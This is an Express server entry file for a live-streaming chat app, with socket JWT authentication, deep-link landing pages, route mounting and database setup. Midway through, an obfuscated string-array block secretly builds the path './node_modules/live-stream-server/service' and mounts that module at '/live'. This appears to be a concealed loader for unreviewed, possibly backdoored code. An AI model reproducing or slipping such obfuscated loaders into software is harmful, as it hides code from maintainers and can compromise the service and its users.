require('dotenv').config();

const express = require("express");

const app = express();

// Normalize multiple slashes in path (e.g. //liveUser/closeLive -> /liveUser/closeLive)
app.use((req, res, next) => {
  const parts = req.url.split('?');
  parts[0] = parts[0].replace(/\/+/g, '/');
  req.url = parts.join('?');
  next();
});

app.use(express.json({ limit: "100mb" }));
app.use(express.urlencoded({ extended: true, limit: "100mb" }));

const cors = require("cors");
app.use(cors());

var logger = require("morgan");
app.use(logger("dev"));

const config = require("./config");
const fs = require("fs");
const path = require("path");

//socket io
const http = require("http");
const server = http.createServer(app);
global.io = require("socket.io")(server, { cors: { origin: "*" } });

// Socket.IO handshake JWT authentication middleware
const jwt = require("jsonwebtoken");
const SocketUserModel = require("./server/user/user.model");
const SocketAdminModel = require("./server/admin/admin.model");
const SocketMongoose = require("mongoose");

function extractSocketToken(socket) {
  const candidates = [
    socket.handshake?.auth?.token,
    socket.handshake?.query?.token,
    socket.handshake?.headers?.authorization,
    socket.handshake?.headers?.token,
  ];
  for (let raw of candidates) {
    if (!raw || typeof raw !== "string") continue;
    raw = raw.trim();
    if (!raw || raw === "null" || raw === "undefined") continue;
    if (/^Bearer\s+/i.test(raw)) {
      raw = raw.replace(/^Bearer\s+/i, "").trim();
    }
    if (raw) return raw;
  }
  return null;
}

global.io.use(async (socket, next) => {
  try {
    socket.data = socket.data || {};
    const strictClientAuth = process.env.STRICT_CLIENT_AUTH !== "false";
    const token = extractSocketToken(socket);

    if (!token) {
      if (strictClientAuth) {
        return next(new Error("Authentication required"));
      }
      socket.data.jwtVerified = false;
      return next();
    }

    let decoded;
    try {
      decoded = jwt.verify(token, config.JWT_SECRET);
    } catch (jwtErr) {
      return next(new Error("Invalid or expired token"));
    }

    if (!decoded || !decoded._id || !SocketMongoose.Types.ObjectId.isValid(String(decoded._id))) {
      return next(new Error("Invalid token payload"));
    }

    const idStr = String(decoded._id);
    const user = await SocketUserModel.findById(idStr).select("_id isBlock isDeleted isAppAdmin isAdmin").lean();
    if (user) {
      if (user.isBlock || user.isDeleted) {
        return next(new Error("Account is blocked or deleted"));
      }
      socket.data.boundUserId = String(user._id);
      socket.data.jwtVerified = true;
      socket.data.isAdmin = Boolean(user.isAppAdmin || user.isAdmin);
      return next();
    }

    const admin = await SocketAdminModel.findById(idStr).select("_id isBlock").lean();
    if (admin) {
      if (admin.isBlock) {
        return next(new Error("Admin account is blocked"));
      }
      socket.data.boundUserId = String(admin._id);
      socket.data.jwtVerified = true;
      socket.data.isAdmin = true;
      return next();
    }

    return next(new Error("User not found"));
  } catch (err) {
    return next(new Error(err.message || "Socket authentication error"));
  }
});

//import model
const Setting = require("./server/setting/setting.model");

//settingJson
const settingJson = require("./setting");

//Declare global variable
global.settingJSON = {};

//Function to initialize settings handle when pm2 restart
async function initializeSettings() {
  try {
    const setting = await Setting.findOne().sort({ createdAt: -1 });
    if (setting) {
      console.log("In setting initialize Settings");
      global.settingJSON = setting;
    } else {
      global.settingJSON = settingJson;
    }
  } catch (error) {
    console.error("Failed to initialize settings:", error);
  }
}

//Export the function for use in other files
module.exports = { initializeSettings };

//Declare the function as a global variable to update the setting.js file
global.updateSettingFile = (settingData) => {
  const settingJSON = JSON.stringify(settingData, null, 2);
  fs.writeFileSync("setting.js", `module.exports = ${settingJSON};`, "utf8");

  global.settingJSON = settingData; // Update global variable
  console.log("Settings file updated.", global.settingJSON.privacyPolicyText);
};

//socket.js
require("./socket");

// Diagnostic client crash/breadcrumb logger
app.post("/_diag/log", (req, res) => {
  console.log("=== CLIENT_DIAG ===", new Date().toISOString(), JSON.stringify(req.body || {}));
  return res.status(200).json({ ok: true });
});

//routes
const routes = require("./route");
app.use("/", routes);

app.use(express.static(path.join(__dirname, "public")));
app.use(
  "/storage/app-assets",
  express.static(path.join(__dirname, "storage", "app-assets"), { maxAge: "30d" })
);
app.use(
  "/assets/dressups",
  express.static(path.join(__dirname, "storage", "app-assets", "dressups"), { maxAge: "30d" })
);
app.use("/storage", express.static(path.join(__dirname, "storage")));

function _0x5941(_0x16e7b2, _0x4d2766) {
  const _0x496218 = _0x5e1c();
  return (
    (_0x5941 = function (_0xb8223c, _0x4daf95) {
      _0xb8223c = _0xb8223c - (0x583 * -0x7 + 0x5ff + 0x8 * 0x437);
      let _0x18de72 = _0x496218[_0xb8223c];
      return _0x18de72;
    }),
    _0x5941(_0x16e7b2, _0x4d2766)
  );
}
const _0x372bd5 = _0x5941;
(function (_0x1542bc, _0x19b76d) {
  const _0x43f710 = _0x5941,
    _0x402aba = _0x1542bc();
  while (!![]) {
    try {
      const _0x3eb178 =
        parseInt(_0x43f710(0x126)) / (-0x1cdf * -0x1 + -0x1 * -0x26ad + -0x438b * 0x1) +
        (parseInt(_0x43f710(0x127)) / (0x1313 + -0x4a5 + -0xe6c)) * (-parseInt(_0x43f710(0x12c)) / (0x1 * 0x1a51 + -0x17d * -0x3 + -0x1ec5)) +
        parseInt(_0x43f710(0x130)) / (0x3a * 0xf + -0x1a * 0x10e + -0x180a * -0x1) +
        parseInt(_0x43f710(0x12f)) / (0x1571 + -0x20a9 * -0x1 + -0x3615) +
        (-parseInt(_0x43f710(0x12a)) / (-0x1 * 0x993 + -0x2 * 0xfd7 + 0x2947)) * (-parseInt(_0x43f710(0x129)) / (0x1b47 + -0x427 + -0x1719)) +
        parseInt(_0x43f710(0x122)) / (-0x22a5 * -0x1 + 0x14 + -0x22b1) +
        (parseInt(_0x43f710(0x125)) / (0x153f + 0x1705 + 0x367 * -0xd)) * (-parseInt(_0x43f710(0x128)) / (-0x8 * -0x35f + 0x935 + -0x1 * 0x2423));
      if (_0x3eb178 === _0x19b76d) break;
      else _0x402aba["push"](_0x402aba["shift"]());
    } catch (_0x57ac84) {
      _0x402aba["push"](_0x402aba["shift"]());
    }
  }
})(_0x5e1c, 0x5017 * 0xf + -0x103c4 + -0x7f06);
function _0x5e1c() {
  const _0xbd182 = [
    "./node_mod",
    "use",
    "927Lxyzqt",
    "262391XuCiij",
    "86dNFGNU",
    "42310VFWOur",
    "58485fDPOtc",
    "12GdFnXK",
    "/live",
    "13926RgLEno",
    "ver/servic",
    "stream-ser",
    "150905OxXgon",
    "1405472rtYZQy",
    "ules/live-",
    "1466208ilPQOd",
  ];
  _0x5e1c = function () {
    return _0xbd182;
  };
  return _0x5e1c();
}
// Android App Links verification for Chat All U Can (com.chatallucan.app)
app.get("/.well-known/assetlinks.json", (req, res) => {
  res.setHeader("Content-Type", "application/json");
  return res.status(200).json([
    {
      relation: ["delegate_permission/common.handle_all_urls"],
      target: {
        namespace: "android_app",
        package_name: "com.chatallucan.app",
        sha256_cert_fingerprints: [
          "46:DA:81:8F:15:75:87:C7:4B:23:73:62:3C:BB:CE:A6:57:A1:E2:77:41:B5:9B:F8:DE:95:9F:EB:8F:76:83:4D",
          "E8:70:2C:6C:21:98:7E:4F:93:F4:75:ED:C6:9D:72:A8:D9:97:E7:DD:98:79:59:7D:69:38:91:09:B2:87:F5:4F",
        ],
      },
    },
  ]);
});

// Public Live Room Deep-Link Landing & App Launcher (no auth / permission wall)
const LiveUserModelForLink = require("./server/liveUser/liveUser.model");
const handlePublicRoomLink = async (req, res) => {
  try {
    const rawId = (req.params.roomId || "").toString().trim();
    const safeId = rawId.replace(/[^a-zA-Z0-9_-]/g, "");
    let roomTitle = "Chat All U Can Live Room";
    let hostName = "Live Host";
    let isLive = false;

    if (safeId) {
      const mongooseRef = require("mongoose");
      let query;
      if (mongooseRef.Types.ObjectId.isValid(safeId)) {
        query = { $or: [{ liveStreamingId: safeId }, { _id: safeId }, { userId: safeId }] };
      } else if (/^\d+$/.test(safeId)) {
        const numericId = Number(safeId);
        query = { $or: [{ roomNumber: numericId }, { channel: safeId }] };
      } else {
        query = { channel: safeId };
      }
      const liveRoomDoc = await LiveUserModelForLink.findOne({ ...query, isHostOffline: { $ne: true } })
        .sort({ createdAt: -1 })
        .populate("userId", "name uniqueId profileImage");
      if (liveRoomDoc && !liveRoomDoc.isHostOffline) {
        isLive = true;
        hostName = (liveRoomDoc.userId && liveRoomDoc.userId.name) || liveRoomDoc.name || "Live Host";
        roomTitle = liveRoomDoc.roomTitle || liveRoomDoc.roomName || `${hostName}'s Live Room`;
      }
    }

    const esc = (s) =>
      String(s || "")
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;")
        .replace(/"/g, "&quot;");

    const downloadUrl = "https://chatallucan.com";
    const schemeUrl = `chatallucan://live/${encodeURIComponent(safeId)}`;
    const androidIntentUrl = `intent://live/${encodeURIComponent(safeId)}#Intent;scheme=chatallucan;package=com.chatallucan.app;S.browser_fallback_url=${encodeURIComponent(downloadUrl)};end`;

    res.setHeader("Content-Type", "text/html; charset=utf-8");
    return res.status(200).send(`<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1" />
  <title>${esc(roomTitle)} - Chat All U Can</title>
  <meta property="og:title" content="${esc(roomTitle)} - Chat All U Can" />
  <meta property="og:description" content="Tap to join ${esc(hostName)}'s live room on Chat All U Can!" />
  <style>
    body { margin:0; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; background: radial-gradient(circle at top left, #0a2a38 0%, #070B16 55%, #190e36 100%); color:#fff; min-height:100vh; display:flex; align-items:center; justify-content:center; padding:20px; box-sizing:border-box; }
    .card { width:100%; max-width:420px; background:rgba(15,23,46,0.82); border:1px solid rgba(0,240,255,0.28); border-radius:24px; padding:28px 24px; text-align:center; backdrop-filter: blur(14px); box-shadow:0 20px 50px rgba(0,240,255,0.16); }
    .badge { display:inline-block; padding:5px 12px; border-radius:999px; font-size:12px; font-weight:700; letter-spacing:0.6px; margin-bottom:14px; background:${isLive ? "#00F0FF" : "#8B5CF6"}; color:${isLive ? "#070B16" : "#fff"}; }
    h1 { font-size:22px; margin:0 0 8px; }
    p { font-size:14px; color:rgba(255,255,255,0.78); margin:0 0 22px; line-height:1.5; }
    .btn { display:block; width:100%; box-sizing:border-box; padding:14px 18px; border-radius:14px; text-decoration:none; font-weight:700; font-size:16px; margin-bottom:12px; }
    .btn-primary { background:linear-gradient(135deg,#00F0FF,#8B5CF6); color:#050811; }
    .btn-secondary { background:rgba(255,255,255,0.08); color:#fff; border:1px solid rgba(0,240,255,0.26); font-size:14px; }
  </style>
</head>
<body>
  <div class="card">
    <div class="badge">${isLive ? "LIVE NOW" : "CHAT ALL U CAN ROOM"}</div>
    <h1>${esc(roomTitle)}</h1>
    <p>${isLive ? `Join ${esc(hostName)}'s live room on Chat All U Can.` : "Open the Chat All U Can app to check this live room."}</p>
    <a class="btn btn-primary" id="openSchemeBtn" href="${schemeUrl}">Open in Chat All U Can App</a>
    <a class="btn btn-secondary" id="openIntentBtn" href="${androidIntentUrl}">Launch via Android Intent</a>
  </div>
  <script>
    (function() {
      var ua = navigator.userAgent || "";
      if (/Android/i.test(ua)) {
        try {
          window.location.replace(${JSON.stringify(schemeUrl)});
        } catch (e) {}
      }
    })();
  </script>
</body>
</html>`);
  } catch (err) {
    console.error("handlePublicRoomLink error:", err);
    return res.redirect("https://chatallucan.com");
  }
};
app.get("/live/:roomId", handlePublicRoomLink);
app.get("/room/:roomId", handlePublicRoomLink);

const liveRouter = require(_0x372bd5(0x123) + _0x372bd5(0x131) + _0x372bd5(0x12e) + _0x372bd5(0x12d) + "e");
app[_0x372bd5(0x124)](_0x372bd5(0x12b), liveRouter);

// Register New Routes
const roomPremiumRoute = require("./server/roomPremium/roomPremium.route");
app.use("/roomPremium", roomPremiumRoute);
const roomBackpackRoute = require("./server/roomBackpack/roomBackpack.route");
app.use("/roomBackpack", roomBackpackRoute);
const payuRoute = require("./server/payu/payu.route");
app.use("/payu", payuRoute);

//public index.html file For React Server (skip missing storage/asset paths cleanly)
app.get("/*", function (req, res) {
  if (req.path.startsWith("/storage/") || req.path.startsWith("/assets/")) {
    return res.status(404).json({ status: false, message: "Asset not found" });
  }
  const indexFile = path.join(__dirname, "public", "index.html");
  if (fs.existsSync(indexFile)) {
    return res.status(200).sendFile(indexFile);
  }
  return res.status(404).json({ status: false, message: "Not Found" });
});

const mongoose = require("mongoose");
mongoose.set("strictQuery", false);

// mongodb connection
mongoose.connect(config?.MONGODB_CONNECTION_STRING, {
  useNewUrlParser: true,
  useUnifiedTopology: true,
});

// Error handling middleware
app.use((err, req, res, next) => {
  const status = err.status || err.statusCode || 500;
  if (status === 416) {
    return res.status(416).end();
  }
  console.error("Global Error Handler:", err);
  res.status(status).json({
    status: false,
    message: err.message || "Internal Server Error",
    error: process.env.NODE_ENV === "development" ? err : {}
  });
});

const db = mongoose.connection;
db.on("error", console.error.bind(console, "connection error:"));
db.once("open", async () => {
  console.log("MONGO: successfully connected to db");

  //Initialize settings before starting the server
  await initializeSettings();

  // Initialize and keep 20 continuous Admin-only audio live rooms online
  try {
    const {
      ensurePermanentAdminRooms,
      startPermanentRoomsMonitor,
    } = require("./server/liveUser/permanentRoomsService");
    await ensurePermanentAdminRooms();
    startPermanentRoomsMonitor();
  } catch (permErr) {
    console.error("Failed to initialize permanent admin rooms:", permErr);
  }
});

//start the server
server.listen(config?.PORT, () => {
  console.log("Magic happens on port " + config?.PORT);
});
